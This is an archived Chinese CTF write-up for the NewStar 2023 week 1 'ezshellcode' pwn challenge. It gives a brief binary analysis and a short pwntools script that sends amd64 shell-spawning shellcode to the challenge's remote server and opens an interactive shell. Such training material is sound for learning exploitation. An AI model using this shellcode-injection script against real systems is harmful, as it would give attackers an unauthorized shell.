---
title: newstar2023 week1 - ezshellcode
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/25/W1_ezshellcode
published_at: '2023-09-25'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:a24d54de2f7cd323c7ccd203ddd77f4798cd4309e6b8fc52d52f6c61046fab56
---

> **原文标题**：newstar2023 week1 - ezshellcode
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/25/W1_ezshellcode>
> **发布日期**：2023-09-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`ezshellcode`, NX on, PIE off, Canary off, RELRO partial
ghidra分析为64位程序

## 解题思路

输入一段shellcode就会直接运行了，发一段64位sh的shellcode即可

## EXPLOIT

```iseeu
from pwn import *
sh = remote("node4.buuoj.cn", 27766)
shc = asm(shellcraft.amd64.linux.sh(), arch='amd64')
sh.sendline(shc)
sh.interactive()
```

Done.
